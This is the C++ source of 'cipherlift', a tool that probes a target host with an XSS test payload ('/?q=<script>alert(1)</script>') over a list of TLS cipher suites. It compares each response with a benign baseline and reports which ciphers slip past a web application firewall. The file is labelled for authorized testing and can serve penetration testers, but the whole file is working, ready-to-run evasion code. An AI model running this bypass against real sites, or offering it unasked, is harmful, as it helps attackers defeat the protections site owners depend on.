// cipherlift.cpp — find a TLS cipher that bypasses a WAF.
// FOR AUTHORIZED TESTING ONLY.
//
// Idea (original: LandGrey/cipherlift, Python): some WAFs cannot
// inspect certain TLS cipher suites, so sending the same HTTP payload with a
// different cipher may slip past them. We complete a real TLS handshake per
// cipher, send the payload (repeatedly, -n) and judge the response both by
// status code and by content: the body is compared against a benign baseline
// request made with the same cipher, so a WAF block page served with a 200
// status is still recognised as blocked. A cipher bypasses the WAF when its
// payload responses are allowed (by status and by content) while at least
// one other cipher is blocked.
//
// This build links against the system OpenSSL 3 DLLs through import libraries
// generated from the DLLs themselves (no OpenSSL headers needed): the handful
// of functions used here are declared manually with opaque types.
//
// Usage:
//   cipherlift -t <host> [-p 443] [-u <path>] [-c cipher1,cipher2]
//                        [-l ciphers.txt] [-T timeout_ms] [-v]

#ifdef _WIN32
#include <winsock2.h>
#include <ws2tcpip.h>
#pragma comment(lib, "ws2_32.lib")
#define OSSL_IMP __declspec(dllimport)
#define OSSL_CC __cdecl
typedef int socklen_type;
#else
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/select.h>
#include <sys/time.h>
typedef int SOCKET;
typedef socklen_t socklen_type;
#define INVALID_SOCKET (-1)
#define SOCKET_ERROR (-1)
#define closesocket close
#define WSAGetLastError() (errno)
#define WSAEWOULDBLOCK EWOULDBLOCK
#ifndef FIONBIO
#define FIONBIO 0x5421
#endif
static inline int ioctlsocket(SOCKET s, long, unsigned long* arg) {
    int flags = fcntl(s, F_GETFL, 0);
    if (*arg)
        fcntl(s, F_SETFL, flags | O_NONBLOCK);
    else
        fcntl(s, F_SETFL, flags & ~O_NONBLOCK);
    return 0;
}
#define OSSL_IMP
#define OSSL_CC
#endif
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>
#include <fstream>
#include <map>
#include <set>
#include <algorithm>

// ---------------------------------------------------------------------------
// Minimal OpenSSL declarations (opaque types, no headers)
// ---------------------------------------------------------------------------

typedef struct ssl_ctx_st SSL_CTX;
typedef struct ssl_st SSL;
typedef struct bio_st BIO;
typedef struct ssl_method_st SSL_METHOD;
typedef struct ssl_cipher_st SSL_CIPHER;

extern "C" {
OSSL_IMP const SSL_METHOD* OSSL_CC TLS_client_method(void);
OSSL_IMP SSL_CTX* OSSL_CC SSL_CTX_new(const SSL_METHOD*);
OSSL_IMP void OSSL_CC SSL_CTX_free(SSL_CTX*);
OSSL_IMP int OSSL_CC SSL_CTX_set_cipher_list(SSL_CTX*, const char*);
OSSL_IMP int OSSL_CC SSL_CTX_set_security_level(SSL_CTX*, int);
OSSL_IMP long OSSL_CC SSL_CTX_ctrl(SSL_CTX*, int, long, void*);
OSSL_IMP SSL* OSSL_CC SSL_new(SSL_CTX*);
OSSL_IMP void OSSL_CC SSL_free(SSL*);
OSSL_IMP void OSSL_CC SSL_set_bio(SSL*, BIO*, BIO*);
OSSL_IMP int OSSL_CC SSL_connect(SSL*);
OSSL_IMP int OSSL_CC SSL_get_error(const SSL*, int);
OSSL_IMP const SSL_CIPHER* OSSL_CC SSL_get_current_cipher(const SSL*);
OSSL_IMP const char* OSSL_CC SSL_CIPHER_get_name(const SSL_CIPHER*);
OSSL_IMP int OSSL_CC SSL_write(SSL*, const void*, int);
OSSL_IMP int OSSL_CC SSL_read(SSL*, void*, int);
OSSL_IMP int OSSL_CC SSL_shutdown(SSL*);
OSSL_IMP BIO* OSSL_CC BIO_new_socket(int, int);
}

// ---------------------------------------------------------------------------
// Defaults
// ---------------------------------------------------------------------------

static const char* DEFAULT_PATH = "/?q=<script>alert(1)</script>";

static const std::vector<std::string> DEFAULT_CIPHERS = {
    "ECDHE-RSA-AES256-GCM-SHA384", "ECDHE-RSA-AES128-GCM-SHA256",
    "ECDHE-ECDSA-AES256-GCM-SHA384", "ECDHE-ECDSA-AES128-GCM-SHA256",
    "ECDHE-RSA-AES256-SHA", "ECDHE-RSA-AES128-SHA",
    "ECDHE-ECDSA-AES256-SHA", "ECDHE-ECDSA-AES128-SHA",
    "DHE-RSA-AES256-SHA", "DHE-RSA-AES128-SHA",
    "AES256-SHA256", "AES128-SHA256",
    "AES256-SHA", "AES128-SHA",
    "CAMELLIA256-SHA", "CAMELLIA128-SHA",
    "SEED-SHA", "DES-CBC3-SHA",
};

struct RawResp {
    bool handshake = false;
    std::string negotiated;
    int status = 0;
    std::string body;
    std::string error;
};

struct CipherResult {
    std::string cipher;
    std::string negotiated;
    bool handshake = false;
    bool have_benign = false;
    int benign_status = 0;
    std::string benign_body;
    std::vector<RawResp> payload;
    std::string error;
    std::string verdict; // blocked | allowed | error
    int status = 0;
    int status_blocked = 0;
    int content_blocked = 0;
    int responded = 0;
};

static std::string read_full_response(SSL* ssl) {
    std::string raw;
    char buf[8192];
    while (raw.size() <= 1024 * 1024) {
        int n = SSL_read(ssl, buf, (int)sizeof(buf));
        if (n <= 0) break;
        raw.append(buf, n);
    }
    return raw;
}

static std::string decode_chunked(const std::string& in) {
    std::string out;
    size_t pos = 0;
    while (pos < in.size()) {
        size_t eol = in.find("\r\n", pos);
        if (eol == std::string::npos) break;
        std::string sztxt = in.substr(pos, eol - pos);
        size_t semi = sztxt.find(';');
        if (semi != std::string::npos) sztxt = sztxt.substr(0, semi);
        long sz = std::strtol(sztxt.c_str(), nullptr, 16);
        if (sz <= 0) break;
        size_t start = eol + 2;
        out.append(in.substr(start, (size_t)sz));
        pos = start + (size_t)sz + 2; // skip trailing CRLF
    }
    return out;
}

static void parse_response(const std::string& raw, RawResp& r) {
    size_t hdr_end = std::string::npos, body_start = 0;
    size_t p = raw.find("\r\n\r\n");
    if (p != std::string::npos) { hdr_end = p; body_start = p + 4; }
    else if ((p = raw.find("\n\n")) != std::string::npos) { hdr_end = p; body_start = p + 2; }
    std::string head = (hdr_end == std::string::npos) ? raw : raw.substr(0, hdr_end);
    size_t sp = head.find(' ');
    if (sp != std::string::npos) r.status = std::atoi(head.c_str() + sp + 1);

    std::map<std::string, std::string> hdrs;
    size_t pos = head.find('\n');
    while (pos != std::string::npos && pos + 1 < head.size()) {
        size_t eol = head.find('\n', pos + 1);
        std::string line = head.substr(pos + 1, (eol == std::string::npos ? head.size() : eol) - pos - 1);
        if (!line.empty() && line.back() == '\r') line.pop_back();
        size_t colon = line.find(':');
        if (colon != std::string::npos) {
            std::string k = line.substr(0, colon);
            std::string v = line.substr(colon + 1);
            std::transform(k.begin(), k.end(), k.begin(), [](unsigned char c) { return (char)std::tolower(c); });
            size_t b = v.find_first_not_of(" \t");
            if (b != std::string::npos) v = v.substr(b);
            hdrs[k] = v;
        }
        if (eol == std::string::npos) break;
        pos = eol;
    }

    std::string body = (body_start <= raw.size()) ? raw.substr(body_start) : "";
    auto te = hdrs.find("transfer-encoding");
    auto cl = hdrs.find("content-length");
    if (te != hdrs.end() && te->second.find("chunked") != std::string::npos) {
        body = decode_chunked(body);
    } else if (cl != hdrs.end()) {
        long want = std::strtol(cl->second.c_str(), nullptr, 10);
        if (want >= 0 && (size_t)want < body.size()) body.resize((size_t)want);
    }
    r.body = body;
}

static SOCKET connect_socket(const std::string& host, int port, int timeout_ms, std::string& err) {
    addrinfo hints{}, *res = nullptr;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host.c_str(), std::to_string(port).c_str(), &hints, &res) != 0 || !res) {
        err = "cannot resolve " + host;
        return INVALID_SOCKET;
    }
    SOCKET s = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (s == INVALID_SOCKET) {
        err = "socket() failed";
        freeaddrinfo(res);
        return INVALID_SOCKET;
    }
    u_long mode = 1;
    ioctlsocket(s, FIONBIO, &mode);
    int rc = connect(s, res->ai_addr, (int)res->ai_addrlen);
    if (rc == SOCKET_ERROR && WSAGetLastError() == WSAEWOULDBLOCK) {
        fd_set wfds;
        FD_ZERO(&wfds);
        FD_SET(s, &wfds);
        timeval tv{ timeout_ms / 1000, (timeout_ms % 1000) * 1000 };
        int sel = select((int)s + 1, nullptr, &wfds, nullptr, &tv);
        if (sel <= 0) {
            err = "connect timeout";
            closesocket(s);
            freeaddrinfo(res);
            return INVALID_SOCKET;
        }
        int soerr = 0;
        int slen = sizeof(soerr);
        getsockopt(s, SOL_SOCKET, SO_ERROR, (char*)&soerr, (socklen_type*)&slen);
        if (soerr != 0) {
            err = "connect failed (" + std::to_string(soerr) + ")";
            closesocket(s);
            freeaddrinfo(res);
            return INVALID_SOCKET;
        }
    } else if (rc == SOCKET_ERROR) {
        err = "connect failed";
        closesocket(s);
        freeaddrinfo(res);
        return INVALID_SOCKET;
    }
    mode = 0;
    ioctlsocket(s, FIONBIO, &mode);
    long tv = (long)timeout_ms;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char*)&tv, sizeof(tv));
    freeaddrinfo(res);
    return s;
}

static RawResp try_once(const std::string& host, int port, const std::string& cipher,
                        const std::string& path, int timeout_ms) {
    RawResp a;

    SSL_CTX* ctx = SSL_CTX_new(TLS_client_method());
    if (!ctx) {
        a.error = "SSL_CTX_new failed";
        return a;
    }
    SSL_CTX_set_security_level(ctx, 0); // allow legacy ciphers
    // Cap at TLS 1.2: TLS 1.3 ignores the TLS 1.2 cipher list.
    SSL_CTX_ctrl(ctx, 124 /* SSL_CTRL_SET_MAX_PROTO_VERSION */, 0x0303 /* TLS 1.2 */, nullptr);
    SSL_CTX_ctrl(ctx, 123 /* SSL_CTRL_SET_MIN_PROTO_VERSION */, 0x0301 /* TLS 1.0 */, nullptr);
    if (SSL_CTX_set_cipher_list(ctx, cipher.c_str()) != 1) {
        a.error = "cipher not accepted by OpenSSL";
        SSL_CTX_free(ctx);
        return a;
    }

    std::string err;
    SOCKET s = connect_socket(host, port, timeout_ms, err);
    if (s == INVALID_SOCKET) {
        a.error = err;
        SSL_CTX_free(ctx);
        return a;
    }

    SSL* ssl = SSL_new(ctx);
    BIO* bio = BIO_new_socket((int)s, 1); // close the socket with the BIO
    SSL_set_bio(ssl, bio, bio);

    int r = SSL_connect(ssl);
    if (r != 1) {
        int e = SSL_get_error(ssl, r);
        a.error = "handshake failed (ssl error " + std::to_string(e) + ")";
        SSL_free(ssl);
        SSL_CTX_free(ctx);
        return a;
    }
    a.handshake = true;
    const SSL_CIPHER* c = SSL_get_current_cipher(ssl);
    a.negotiated = c ? SSL_CIPHER_get_name(c) : "?";

    std::string req = "GET " + path + " HTTP/1.0\r\nHost: " + host + "\r\n\r\n";
    if (SSL_write(ssl, req.data(), (int)req.size()) <= 0) {
        a.error = "write failed";
        SSL_shutdown(ssl);
        SSL_free(ssl);
        SSL_CTX_free(ctx);
        return a;
    }
    std::string raw = read_full_response(ssl);
    if (!raw.empty()) {
        parse_response(raw, a);
    } else {
        a.error = "no HTTP response";
    }

    SSL_shutdown(ssl);
    SSL_free(ssl);
    SSL_CTX_free(ctx);
    return a;
}

static void usage() {
    std::printf(
        "cipherlift (C++ port) 1.0\n"
        "usage: cipherlift -t <host> [options]\n"
        "  -t <host>      target host (required)\n"
        "  -p <port>      target port (443)\n"
        "  -u <path>      request path with the payload (/?q=<script>alert(1)</script>)\n"
        "  -c <list>      comma-separated OpenSSL cipher names\n"
        "  -l <file>      file with one cipher per line\n"
        "  -T <ms>        timeout (5000)\n"
        "  -n <count>     payload requests per cipher (3)\n"
        "  -b <path>      benign baseline path for content verdict (/)\n"
        "  -B             skip benign baseline (status-code verdict only)\n"
        "  -j <file>      write results as JSON\n"
        "  -v             verbose\n"
        "  -h             this help\n");
}

int main(int argc, char** argv) {
#ifdef _WIN32
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
#endif

    std::string host, path = DEFAULT_PATH, cipher_arg, list_file, json_path;
    std::string benign_path = "/";
    int port = 443, timeout_ms = 5000, repeats = 3;
    bool verbose = false, use_benign = true;

    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto next = [&](const char* what) -> const char* {
            if (i + 1 >= argc) {
                std::fprintf(stderr, "error: %s needs a value\n", what);
                std::exit(2);
            }
            return argv[++i];
        };
        if (a == "-h" || a == "--help") { usage(); return 0; }
        else if (a == "-t") host = next("-t");
        else if (a == "-p") port = std::atoi(next("-p"));
        else if (a == "-u") path = next("-u");
        else if (a == "-c") cipher_arg = next("-c");
        else if (a == "-l") list_file = next("-l");
        else if (a == "-T") timeout_ms = std::atoi(next("-T"));
        else if (a == "-n") {
            repeats = std::atoi(next("-n"));
            if (repeats < 1) { std::fprintf(stderr, "error: -n must be >= 1\n"); return 2; }
        }
        else if (a == "-b") benign_path = next("-b");
        else if (a == "-B") use_benign = false;
        else if (a == "-j" || a == "--json") json_path = next("-j");
        else if (a == "-v") verbose = true;
        else { std::fprintf(stderr, "error: unknown option %s\n", a.c_str()); usage(); return 2; }
    }
    if (host.empty()) { usage(); return 2; }

    std::vector<std::string> ciphers;
    if (!cipher_arg.empty()) {
        size_t pos = 0;
        while (pos <= cipher_arg.size()) {
            size_t comma = cipher_arg.find(',', pos);
            std::string c = cipher_arg.substr(pos, comma == std::string::npos ? std::string::npos : comma - pos);
            if (!c.empty()) ciphers.push_back(c);
            if (comma == std::string::npos) break;
            pos = comma + 1;
        }
    } else if (!list_file.empty()) {
        std::ifstream f(list_file);
        if (!f) { std::fprintf(stderr, "error: cannot read %s\n", list_file.c_str()); return 2; }
        std::string line;
        while (std::getline(f, line)) {
            if (!line.empty() && line.back() == '\r') line.pop_back();
            if (!line.empty() && line[0] != '#') ciphers.push_back(line);
        }
    } else {
        ciphers = DEFAULT_CIPHERS;
    }
    if (ciphers.empty()) { std::fprintf(stderr, "error: empty cipher list\n"); return 2; }

    std::printf("cipherlift 1.0 (C++ port)\n");
    std::printf("[*] target: %s:%d\n[*] path  : %s\n[*] %zu cipher(s)\n\n",
                host.c_str(), port, path.c_str(), ciphers.size());
    std::printf("%-32s %-32s %-6s %s\n", "CIPHER", "NEGOTIATED", "STATUS", "NOTE");
    std::printf("%s\n", std::string(100, '-').c_str());

    std::vector<CipherResult> results;
    for (const auto& c : ciphers) {
        CipherResult r;
        r.cipher = c;
        auto note_resp = [&](const RawResp& x) {
            if (x.handshake) {
                r.handshake = true;
                if (r.negotiated.empty()) r.negotiated = x.negotiated;
            } else if (r.error.empty()) {
                r.error = x.error;
            }
        };
        if (use_benign) {
            RawResp b = try_once(host, port, c, benign_path, timeout_ms);
            note_resp(b);
            if (b.handshake && b.status > 0) {
                r.have_benign = true;
                r.benign_status = b.status;
                r.benign_body = b.body;
            }
        }
        for (int k = 0; k < repeats; ++k) {
            RawResp p = try_once(host, port, c, path, timeout_ms);
            note_resp(p);
            r.payload.push_back(p);
        }
        results.push_back(r);
    }

    // Blocked-body signatures: bodies served together with an error status.
    std::set<std::string> blocked_bodies;
    for (const auto& r : results) {
        for (const auto& p : r.payload) {
            if (p.handshake && p.status >= 400 && !p.body.empty()) blocked_bodies.insert(p.body);
        }
    }

    for (auto& r : results) {
        std::map<int, int> freq;
        int best_count = 0;
        for (const auto& p : r.payload) {
            if (!p.handshake) continue;
            if (p.status > 0) {
                r.responded++;
                int cnt = ++freq[p.status];
                if (cnt > best_count) { best_count = cnt; r.status = p.status; }
                if (p.status >= 400) r.status_blocked++;
                bool content_blocked = blocked_bodies.count(p.body) > 0 ||
                    (r.have_benign && p.body != r.benign_body);
                if (content_blocked) r.content_blocked++;
            }
        }
        if (r.responded == 0) {
            r.verdict = "error";
        } else if (r.status_blocked * 2 > r.responded || r.content_blocked * 2 > r.responded) {
            r.verdict = "blocked";
        } else {
            r.verdict = "allowed";
        }
        std::string note = (r.verdict == "error")
            ? (r.error.empty() ? std::string("no response") : r.error)
            : r.verdict;
        std::printf("%-32s %-32s %-6d %s\n", r.cipher.c_str(), r.negotiated.c_str(), r.status, note.c_str());
        if (verbose) {
            size_t body_bytes = 0;
            for (const auto& p : r.payload) {
                if (p.status > 0) { body_bytes = p.body.size(); break; }
            }
            std::printf("    payload: %d/%d responded, status-blocked %d, content-blocked %d, body %zu bytes",
                        r.responded, repeats, r.status_blocked, r.content_blocked, body_bytes);
            if (r.have_benign) {
                std::printf("; benign: %d/%zu bytes", r.benign_status, r.benign_body.size());
            }
            std::printf("\n");
            if (!r.error.empty()) {
                std::printf("    (%s)\n", r.error.c_str());
            }
        }
    }

    bool any_blocked = false;
    for (const auto& r : results) {
        if (r.verdict == "blocked") any_blocked = true;
    }
    std::vector<std::string> bypass;
    for (const auto& r : results) {
        if (r.verdict == "allowed" && any_blocked) {
            bypass.push_back(r.cipher + " (" + r.negotiated + ")");
        }
    }

    std::printf("\n");
    if (bypass.empty()) {
        std::printf("[-] no WAF bypass found with the tested ciphers\n");
    } else {
        std::printf("[+] %zu bypassing cipher(s):\n", bypass.size());
        for (const auto& b : bypass) std::printf("    %s\n", b.c_str());
    }

    if (!json_path.empty()) {
        FILE* f = std::fopen(json_path.c_str(), "w");
        if (!f) {
            std::fprintf(stderr, "error: cannot write %s\n", json_path.c_str());
        } else {
            std::fprintf(f, "{\n  \"target\": \"%s\",\n  \"port\": %d,\n  \"path\": \"%s\",\n  \"bypass\": [",
                         host.c_str(), port, path.c_str());
            for (size_t i = 0; i < bypass.size(); i++)
                std::fprintf(f, "%s\"%s\"", i ? ", " : "", bypass[i].c_str());
            std::fprintf(f, "],\n  \"results\": [\n");
            for (size_t i = 0; i < results.size(); i++) {
                const auto& r = results[i];
                std::fprintf(f,
                             "    {\"cipher\": \"%s\", \"negotiated\": \"%s\", \"handshake\": %s, \"verdict\": \"%s\", "
                             "\"status\": %d, \"status_blocked\": %d, \"content_blocked\": %d, \"responded\": %d}%s\n",
                             r.cipher.c_str(), r.negotiated.c_str(), r.handshake ? "true" : "false",
                             r.verdict.c_str(), r.status, r.status_blocked, r.content_blocked, r.responded,
                             i + 1 < results.size() ? "," : "");
            }
            std::fprintf(f, "  ]\n}\n");
            std::fclose(f);
            std::printf("[+] JSON written to %s\n", json_path.c_str());
        }
    }
    return 0;
}
